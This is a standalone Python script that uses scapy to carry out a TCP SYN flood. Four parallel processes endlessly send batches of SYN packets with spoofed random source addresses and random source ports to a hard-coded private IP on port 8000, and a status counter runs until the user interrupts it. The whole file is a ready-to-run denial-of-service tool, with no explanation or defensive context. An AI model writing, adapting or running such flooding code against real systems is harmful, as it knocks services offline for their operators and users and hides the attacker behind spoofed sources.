import multiprocessing as mp
import time
from scapy.all import IP, TCP, send, RandIP, RandShort, conf

conf.verb = 0

TARGET = "192.168.122.152"
PORT = 8000
BATCH = 1000
WORKERS = 4


def flood(target, port, batch):
    from scapy.all import IP, TCP, send, RandIP, RandShort, conf
    conf.verb = 0
    while True:
        pkts = [
            IP(dst=target, src=RandIP()) / TCP(
                sport=RandShort(), dport=port, flags="S")
            for _ in range(batch)
        ]
        send(pkts)


if __name__ == "__main__":
    procs = [
        mp.Process(target=flood, args=(TARGET, PORT, BATCH))
        for _ in range(WORKERS)
    ]
    for p in procs:
        p.start()

    start = time.time()
    try:
        while True:
            time.sleep(1)
            print(f"[+] running {len(procs)} workers, {time.time()-start:.0f}s")
    except KeyboardInterrupt:
        print("\n[!] stopping")
        for p in procs:
            p.terminate()
        for p in procs:
            p.join()